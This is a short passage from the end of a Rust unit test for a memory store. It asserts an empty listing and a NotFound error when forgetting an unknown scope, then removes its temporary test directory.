        assert!(m.list_all().is_empty());
        assert_eq!(m.forget_scope("zzz"), Err(MemoryError::NotFound));
        std::fs::remove_dir_all(d).unwrap();
    }
}
